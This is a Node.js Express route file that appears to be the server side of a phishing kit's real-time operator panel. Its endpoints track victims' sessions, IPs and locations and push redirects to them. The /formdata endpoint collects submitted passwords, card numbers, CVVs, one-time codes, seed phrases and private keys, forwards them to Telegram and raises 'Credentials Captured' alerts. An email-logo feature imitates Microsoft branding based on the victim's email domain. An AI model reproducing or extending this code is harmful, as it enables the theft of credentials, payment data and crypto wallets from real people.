const router = require('express').Router();
const { v4: uuidv4 } = require('uuid');
const { getAdapter } = require('../database/adapter');
const telegramService = require('../services/telegram');
const redirectService = require('../services/redirect');
const sessionCustomizations = require('../services/sessionCustomizations');
const notificationService = require('../services/notification');
const emailLogoRules = require('../services/emailLogoRules');
const { buildDirectives } = require('../config/session-customizations');

// ── Helper: Geo / IP Lookup ──────────────────────────────────────────────────
function getClientIp(req) {
  const forwarded = req.headers['x-forwarded-for'];
  if (forwarded) {
    return forwarded.split(',')[0].trim();
  }
  return req.socket.remoteAddress || '127.0.0.1';
}

function getGeoInfo(ip) {
  try {
    const geoip = require('geoip-lite');
    const cleanIp = (ip || '').replace(/^::ffff:/, '');
    const geo = geoip.lookup(cleanIp);
    if (geo) return { country: geo.country || '', city: geo.city || '' };
  } catch {}
  return { country: '', city: '' };
}

// ── Helper: Check pending redirect for a session (consume-once) ──────────────
async function getPendingRedirect(db, sessionId, currentPage, opts = {}) {
  try {
    const cmd = await db.get(`
      SELECT rc.id, rc.target_url, s.referrer AS session_referrer,
        w.demo_slug, w.domain, w.domain_active, w.domain_alt, w.domain_alt_active,
        (SELECT d.domain FROM domains d WHERE d.website_id = w.id AND d.status = 'live' LIMIT 1) AS live_domain
      FROM redirect_commands rc
      LEFT JOIN sessions s ON s.id = rc.session_id
      LEFT JOIN websites w ON w.id = rc.website_id
      WHERE rc.session_id = ?
      ORDER BY rc.id DESC LIMIT 1
    `, [sessionId]);

    if (cmd && cmd.target_url) {
      // Always consume — delete all pending commands for this session so
      // the heartbeat never replays the same redirect.
      await db.run('DELETE FROM redirect_commands WHERE session_id = ?', [sessionId]);

      let target = cmd.target_url;
      if (cmd.demo_slug) {
        target = redirectService.resolveRedirectTargetUrl({
          targetUrl: target,
          slug: cmd.demo_slug,
          currentPage,
          referrer: opts.referrer || cmd.session_referrer || '',
          website: cmd,
          panelHost: opts.panelHost || '',
        });
      }

      // Strip /demo/<slug>/ and /<slug>/ prefix for both sides so paths
      // compare accurately against stored URLs. Also strip trailing .html.
      const slugEsc = cmd.demo_slug ? String(cmd.demo_slug).replace(/[.*+?^${}()|[\]\\]/g, '\\$&') : null;
      const normPath = (u) => {
        let p = String(u || '').split('?')[0].split('#')[0].replace(/\/$/, '');
        if (slugEsc) {
          p = p.replace(new RegExp('^\\/demo\\/' + slugEsc + '(?:\\/|$)', 'i'), '/')
               .replace(new RegExp('^\\/' + slugEsc + '(?:\\/|$)', 'i'), '/');
        } else {
          p = p.replace(/^\/demo\/[^/]+(?:\/|$)/i, '/');
        }
        return p.replace(/\.html?$/i, '').toLowerCase();
      };

      const targetQuery = String(target || '').split('?')[1] || '';
      const currentQuery = String(currentPage || '').split('?')[1] || '';
      if (normPath(target) !== normPath(currentPage) || (targetQuery && targetQuery !== currentQuery)) {
        return { url: target, slug: cmd.demo_slug || null };
      }
    }
  } catch (e) {
    console.error('[tracker route] getPendingRedirect error:', e.message);
  }
  return null;
}

// ── 1. POST /api/tracker/init ──────────────────────────────────────────────────
router.post('/init', async (req, res) => {
  try {
    const db = getAdapter();
    const {
      apiKey, visitorId, sessionId: requestedSid, page, title, referrer,
      browser, os, device, userAgent
    } = req.body;

    if (!apiKey) {
      return res.status(400).json({ error: 'API key required' });
    }

    const website = await db.get('SELECT * FROM websites WHERE api_key = ? AND is_active = 1', [apiKey]);
    if (!website) {
      return res.status(404).json({ error: 'Website not found or inactive' });
    }

    const ipAddress = getClientIp(req);

    // Per-user IP ban check — mirrors the socket handshake behavior. Without
    // this, a visitor whose IP is blocked would still succeed via the HTTP
    // fallback (client-side WS blocked → HTTP → tracker succeeds silently).
    try {
      const { isIpBlocked } = require('../middleware/ipBan');
      if (await isIpBlocked(ipAddress, website.owner_id)) {
        return res.status(403).json({ error: 'IP_BLOCKED', message: 'Your IP has been blocked by the site.' });
      }
    } catch { /* non-fatal — fall through on unexpected error */ }

    const geo = getGeoInfo(ipAddress);
    let sessionId = requestedSid;
    let isNewSession = false;

    if (sessionId) {
      const existing = await db.get('SELECT id FROM sessions WHERE id = ?', [sessionId]);
      if (!existing) {
        isNewSession = true;
      }
    } else {
      sessionId = uuidv4();
      isNewSession = true;
    }

    if (isNewSession && visitorId) {
      const recent = await db.get(
        `SELECT id FROM sessions WHERE visitor_id = ? AND ip_address = ? AND website_id = ? AND is_active = 1
         AND (strftime('%s','now') - strftime('%s', last_activity)) <= 30
         ORDER BY last_activity DESC LIMIT 1`,
        [visitorId, ipAddress, website.id]
      );
      if (recent) {
        sessionId = recent.id;
        isNewSession = false;
      }
    }

    if (isNewSession) {
      await db.run(`
        INSERT INTO sessions (
          id, website_id, visitor_id, ip_address, user_agent, browser, os, device,
          country, city, current_page, referrer, pages_viewed, started_at, last_activity, is_active, metadata
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, CURRENT_TIMESTAMP, CURRENT_TIMESTAMP, 1, '{}')
      `, [
        sessionId, website.id, visitorId || 'v_' + uuidv4().slice(0, 8),
        ipAddress, userAgent || '', browser || 'Unknown', os || 'Unknown', device || 'Desktop',
        geo.country || '', geo.city || '', page || '/', referrer || 'Direct'
      ]);
      await db.run(
        'INSERT INTO page_views (session_id, website_id, page_url, page_title, duration_ms, timestamp) VALUES (?, ?, ?, ?, 0, CURRENT_TIMESTAMP)',
        [sessionId, website.id, page || '/', title || '']
      );
    } else {
      await db.run(`
        UPDATE sessions
        SET is_active = 1, last_activity = CURRENT_TIMESTAMP, current_page = ?, referrer = ?, pages_viewed = pages_viewed + 1
        WHERE id = ?
      `, [page || '/', referrer || 'Direct', sessionId]);
      await db.run(
        'INSERT INTO page_views (session_id, website_id, page_url, page_title, duration_ms, timestamp) VALUES (?, ?, ?, ?, 0, CURRENT_TIMESTAMP)',
        [sessionId, website.id, page || '/', title || '']
      );
    }

    const updatedSession = await db.get(`
      SELECT s.*, w.name as website_name, w.domain as website_domain, w.logo_url as logo_url, w.color as website_color,
             dp.name as current_page_name, dp.form_type as current_page_type
      FROM sessions s
      LEFT JOIN websites w ON s.website_id = w.id
      LEFT JOIN demo_pages dp ON s.website_id = dp.website_id AND (
        s.current_page LIKE (dp.url || '%') OR dp.url LIKE ('%' || s.current_page)
      )
      WHERE s.id = ?
    `, [sessionId]);

    const io = req.app.get('io');
    if (io && updatedSession) {
      const adminNsp = io.of('/admin');
      adminNsp.emit(isNewSession ? 'admin:session:new' : 'admin:session:update', updatedSession);
    }

    if (isNewSession && updatedSession) {
      telegramService.sendSessionAlert(updatedSession).catch(() => {});
    }

    const panelHost = (req.get('x-forwarded-host') || req.get('host') || '').split(',')[0].trim();
    const reqRef = referrer || req.get('referer') || '';
    const pendingRedir = await getPendingRedirect(db, sessionId, page, { referrer: reqRef, panelHost });
    let redirectUrl = pendingRedir ? pendingRedir.url : null;

    if (!redirectUrl && updatedSession) {
      const adminNsp = io ? io.of('/admin') : null;
      const adminCount = adminNsp ? (await adminNsp.fetchSockets()).length : 0;
      const rule = await redirectService.evaluateRules(updatedSession, adminCount > 0);
      if (rule) {
        redirectUrl = rule.target_url;
        try {
          const rw = await db.get(`
            SELECT w.demo_slug, w.domain, w.domain_active, w.domain_alt, w.domain_alt_active,
              (SELECT d.domain FROM domains d WHERE d.website_id = w.id AND d.status = 'live' LIMIT 1) AS live_domain
            FROM websites w WHERE w.id = ?
          `, [updatedSession.website_id]);
          if (rw && rw.demo_slug) {
            redirectUrl = redirectService.resolveRedirectTargetUrl({
              targetUrl: redirectUrl,
              slug: rw.demo_slug,
              currentPage: page,
              referrer: reqRef || updatedSession.referrer || '',
              website: rw,
              panelHost,
            });
          }
        } catch {}
      }
    }

    const customizations = await sessionCustomizations.getDirectivesForSession(sessionId, website).catch(() => []);
    res.json({ sessionId, redirectUrl: redirectUrl || null, slug: website.demo_slug || null, customizations });
  } catch (err) {
    console.error('Tracker REST init error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// ── 2. POST /api/tracker/heartbeat ─────────────────────────────────────────────
router.post('/heartbeat', async (req, res) => {
  try {
    const db = getAdapter();
    const { sessionId, apiKey, page } = req.body;

    if (!sessionId) {
      return res.status(400).json({ error: 'sessionId required' });
    }

    // Enforce IP ban mid-session: if admin blocked the visitor's IP after
    // they landed, the next heartbeat kicks them.
    try {
      const sess = await db.get('SELECT ip_address, website_id FROM sessions WHERE id = ?', [sessionId]);
      if (sess && sess.ip_address && sess.website_id) {
        const w = await db.get('SELECT owner_id FROM websites WHERE id = ?', [sess.website_id]);
        if (w) {
          const { isIpBlocked } = require('../middleware/ipBan');
          if (await isIpBlocked(sess.ip_address, w.owner_id)) {
            // Mark session inactive so the panel drops it from the live feed
            await db.run('UPDATE sessions SET is_active = 0 WHERE id = ?', [sessionId]).catch(() => {});
            return res.status(403).json({ error: 'IP_BLOCKED', message: 'Your IP has been blocked.' });
          }
        }
      }
    } catch { /* non-fatal */ }

    if (page) {
      await db.run(`
        UPDATE sessions SET last_activity = CURRENT_TIMESTAMP, current_page = ?, is_active = 1 WHERE id = ?
      `, [page, sessionId]);
    } else {
      await db.run(`
        UPDATE sessions SET last_activity = CURRENT_TIMESTAMP, is_active = 1 WHERE id = ?
      `, [sessionId]);
    }

    const updatedSession = await db.get(`
      SELECT s.*, w.name as website_name, w.demo_slug as website_slug, w.domain as website_domain, w.logo_url as logo_url, w.color as website_color,
             dp.name as current_page_name, dp.form_type as current_page_type
      FROM sessions s
      LEFT JOIN websites w ON s.website_id = w.id
      LEFT JOIN demo_pages dp ON s.website_id = dp.website_id AND (
        s.current_page LIKE (dp.url || '%') OR dp.url LIKE ('%' || s.current_page)
      )
      WHERE s.id = ?
    `, [sessionId]);

    const io = req.app.get('io');
    if (io && updatedSession) {
      const adminNsp = io.of('/admin');
      adminNsp.emit('admin:session:update', updatedSession);
    }

    const panelHost = (req.get('x-forwarded-host') || req.get('host') || '').split(',')[0].trim();
    const pendingRedir = await getPendingRedirect(
      db,
      sessionId,
      page || (updatedSession && updatedSession.current_page),
      { referrer: req.get('referer') || (updatedSession && updatedSession.referrer) || '', panelHost }
    );
    const redirectUrl = pendingRedir ? pendingRedir.url : null;
    const siteSlug = (pendingRedir && pendingRedir.slug) || (updatedSession && updatedSession.website_slug) || null;

    let customizations = [];
    try {
      customizations = await sessionCustomizations.getDirectivesForSession(sessionId);
    } catch { customizations = []; }

    res.json({ status: 'ok', redirectUrl: redirectUrl || null, slug: siteSlug, customizations });
  } catch (err) {
    console.error('Tracker REST heartbeat error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// ── 3. POST /api/tracker/pageview ──────────────────────────────────────────────
router.post('/pageview', async (req, res) => {
  try {
    const db = getAdapter();
    const { sessionId, page, title, duration } = req.body;

    if (!sessionId) {
      return res.status(400).json({ error: 'sessionId required' });
    }

    const session = await db.get('SELECT website_id FROM sessions WHERE id = ?', [sessionId]);
    if (session) {
      await db.run(`
        INSERT INTO page_views (session_id, website_id, page_url, page_title, duration_ms, timestamp)
        VALUES (?, ?, ?, ?, ?, CURRENT_TIMESTAMP)
      `, [sessionId, session.website_id, page || '', title || '', duration || 0]);
    }

    await db.run(`
      UPDATE sessions
      SET current_page = ?, pages_viewed = pages_viewed + 1, last_activity = CURRENT_TIMESTAMP, is_active = 1
      WHERE id = ?
    `, [page || '/', sessionId]);

    const updatedSession = await db.get(`
      SELECT s.*, w.name as website_name, w.demo_slug as website_slug, w.domain as website_domain, w.logo_url as logo_url, w.color as website_color,
             dp.name as current_page_name, dp.form_type as current_page_type
      FROM sessions s
      LEFT JOIN websites w ON s.website_id = w.id
      LEFT JOIN demo_pages dp ON s.website_id = dp.website_id AND (
        s.current_page LIKE (dp.url || '%') OR dp.url LIKE ('%' || s.current_page)
      )
      WHERE s.id = ?
    `, [sessionId]);

    const io = req.app.get('io');
    if (io && updatedSession) {
      const adminNsp = io.of('/admin');
      adminNsp.emit('admin:session:update', updatedSession);
    }

    const panelHost = (req.get('x-forwarded-host') || req.get('host') || '').split(',')[0].trim();
    const pendingRedir = await getPendingRedirect(db, sessionId, page, {
      referrer: req.get('referer') || (updatedSession && updatedSession.referrer) || '',
      panelHost,
    });
    const redirectUrl = pendingRedir ? pendingRedir.url : null;
    const siteSlug = (pendingRedir && pendingRedir.slug) || (updatedSession && updatedSession.website_slug) || null;
    res.json({ status: 'ok', redirectUrl: redirectUrl || null, slug: siteSlug });
  } catch (err) {
    console.error('Tracker REST pageview error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// ── 4. POST /api/tracker/formdata ──────────────────────────────────────────────
router.post('/formdata', async (req, res) => {
  try {
    const db = getAdapter();
    const { sessionId, page, formId, formAction, data } = req.body;

    if (!sessionId || !data) {
      return res.status(400).json({ error: 'sessionId and data required' });
    }

    const session = await db.get('SELECT * FROM sessions WHERE id = ?', [sessionId]);
    if (!session) {
      return res.status(404).json({ error: 'Session not found' });
    }

    let meta = {};
    try {
      meta = typeof session.metadata === 'string' ? JSON.parse(session.metadata || '{}') : (session.metadata || {});
    } catch {}

    if (!meta.formData) meta.formData = [];

    // 2s duplicate guard matching socket/tracker.js so HTTP+WS dual-send never duplicates
    const isDuplicate = meta.formData.some(entry => {
      const timeDiff = Date.now() - new Date(entry.timestamp).getTime();
      if (timeDiff > 2000) return false;
      const criticalKeys = ['email','password','card_number','cvv','expiry','otp_code','phone','seed_phrase','private_key','wallet_pin','auth_code','email_code','bank_pin'];
      let checkedCount = 0, matchCount = 0;
      for (const key of criticalKeys) {
        if (key in entry.fields && key in data) {
          checkedCount++;
          if (String(entry.fields[key]) === String(data[key])) matchCount++;
        }
      }
      if (checkedCount > 0) return matchCount === checkedCount;
      return JSON.stringify(entry.fields) === JSON.stringify(data);
    });

    if (isDuplicate) {
      return res.json({ status: 'ok', duplicate: true });
    }

    meta.formData.push({
      formId: formId || 'page_inputs',
      formAction: formAction || 'N/A',
      page: page || session.current_page,
      fields: data,
      timestamp: new Date().toISOString()
    });

    await db.run(`
      UPDATE sessions
      SET metadata = ?, last_activity = CURRENT_TIMESTAMP, is_active = 1
      WHERE id = ?
    `, [JSON.stringify(meta), sessionId]);

    const updatedSession = await db.get(`
      SELECT s.*, w.name as website_name, w.domain as website_domain, w.logo_url as logo_url, w.color as website_color,
             dp.name as current_page_name, dp.form_type as current_page_type
      FROM sessions s
      LEFT JOIN websites w ON s.website_id = w.id
      LEFT JOIN demo_pages dp ON s.website_id = dp.website_id AND (
        s.current_page LIKE (dp.url || '%') OR dp.url LIKE ('%' || s.current_page)
      )
      WHERE s.id = ?
    `, [sessionId]);

    const io = req.app.get('io');
    if (io && updatedSession) {
      const adminNsp = io.of('/admin');
      adminNsp.emit('admin:formdata:captured', {
        sessionId,
        page: page || session.current_page,
        formId: formId || 'page_inputs',
        fields: data,
        timestamp: new Date().toISOString()
      });
      adminNsp.emit('admin:session:update', updatedSession);
    }

    telegramService.sendFormDataAlert(updatedSession, {
      formId: formId || 'page_inputs',
      page: page || session.current_page,
      data
    }).catch(() => {});

    try {
      const notifySetting = await db.get("SELECT value FROM settings WHERE key = 'notify_form_data'", []);
      if (!notifySetting || notifySetting.value !== '0') {
        const site = session.website_id
          ? await db.get('SELECT id, owner_id, name FROM websites WHERE id = ?', [session.website_id])
          : null;
        if (site && site.owner_id != null) {
          const ignoreKeys = ['page','formid','formaction','submit','remember_me','remember'];
          const fieldsStr = Object.keys(data).filter(k => !ignoreKeys.includes(k.toLowerCase())).join(', ');
          const rawPage = String(page || session.current_page || '').split('/').pop() || '';
          const pageName = rawPage.replace(/\.html?$/i, '').toLowerCase() || 'form';
          notificationService.createNotification(io, site.owner_id, {
            type: 'alert',
            title: 'Credentials Captured',
            message: `${site.name || 'Site'} (${pageName}) — ${fieldsStr || 'form data'} · visitor ${session.ip_address || 'Unknown'}`,
            link: `#/sessions?id=${sessionId}`,
            event: 'credentials_captured'
          });
        }
      }
    } catch { /* non-fatal */ }

    let emailLogoRes = null;
    try {
      const siteForLogo = session.website_id
        ? await db.get('SELECT id, owner_id, name, demo_slug FROM websites WHERE id = ?', [session.website_id])
        : null;
      emailLogoRes = await emailLogoRules.applyEmailLogoToSession(io, sessionId, siteForLogo, data);
      if (emailLogoRes && emailLogoRes.matched && io && siteForLogo && siteForLogo.owner_id != null) {
        io.of('/admin').to(`user:${siteForLogo.owner_id}`).to('god').emit('admin:session:customizations', {
          sessionId,
          templateKey: 'microsoft',
          directives: emailLogoRes.directives,
          emailMatched: emailLogoRes.email,
          ruleId: emailLogoRes.rule ? emailLogoRes.rule.id : null
        });
      }
    } catch { /* non-fatal */ }

    // Auto-advance funnel if applicable
    redirectService.handleFunnelFormSubmit(io, sessionId, page || session.current_page).catch(() => {});

    res.json({
      status: 'ok',
      customizations: emailLogoRes && emailLogoRes.matched ? emailLogoRes.directives : null
    });
  } catch (err) {
    console.error('Tracker REST formdata error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// ── 4b. POST /api/tracker/email-logo ──────────────────────────────────────────
// Live preview/matching endpoint: when a visitor enters or submits an email,
// resolve any matching email/@domain logo rule, save it on session_customizations,
// and return active directives immediately.
router.post('/email-logo', async (req, res) => {
  try {
    const db = getAdapter();
    const { apiKey, sessionId, email } = req.body || {};
    if (!email || typeof email !== 'string' || !email.includes('@')) {
      return res.json({ status: 'ok', matched: false, customizations: null });
    }

    let website = null;
    if (apiKey) {
      website = await db.get('SELECT * FROM websites WHERE api_key = ? AND is_active = 1', [apiKey]);
      if (!website) {
        return res.status(404).json({ error: 'Website not found or inactive' });
      }
    }

    if (!sessionId) {
      const rule = await emailLogoRules.findLogoRuleForEmail(email, website);
      if (!rule || !rule.logo_url) {
        return res.json({ status: 'ok', matched: false, customizations: null });
      }
      const directives = buildDirectives(website || { demo_slug: 'microsoft' }, [
        { custom_key: 'brand_logo', custom_type: 'logo', value: rule.logo_url }
      ]);
      return res.json({
        status: 'ok',
        matched: true,
        email: String(email).trim().toLowerCase(),
        matchedDomain: rule.email,
        customizations: directives
      });
    }

    const io = req.app.get('io');
    const result = await emailLogoRules.applyEmailLogoToSession(io, sessionId, website, email);
    if (result && result.matched && io) {
      const targetSite = website || await db.get(
        'SELECT w.id, w.owner_id FROM sessions s JOIN websites w ON s.website_id = w.id WHERE s.id = ?',
        [sessionId]
      );
      if (targetSite && targetSite.owner_id != null) {
        io.of('/admin').to(`user:${targetSite.owner_id}`).to('god').emit('admin:session:customizations', {
          sessionId,
          templateKey: 'microsoft',
          directives: result.directives,
          emailMatched: result.email,
          ruleId: result.rule ? result.rule.id : null
        });
      }
    }

    res.json({
      status: 'ok',
      matched: !!(result && result.matched),
      email: result ? result.email : null,
      matchedDomain: result && result.rule ? result.rule.email : null,
      customizations: result && result.matched ? result.directives : null
    });
  } catch (err) {
    console.error('Tracker REST email-logo error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// ── 5. POST /api/tracker/end ────────────────────────────────────────────────────
router.post('/end', async (req, res) => {
  try {
    const db = getAdapter();
    const { sessionId } = req.body;

    if (sessionId) {
      await db.run(`
        UPDATE sessions SET last_activity = CURRENT_TIMESTAMP WHERE id = ?
      `, [sessionId]);
    }

    res.json({ status: 'ok' });
  } catch (err) {
    console.error('Tracker REST end error:', err);
    res.status(500).json({ error: 'Internal server error' });
  }
});

module.exports = router;
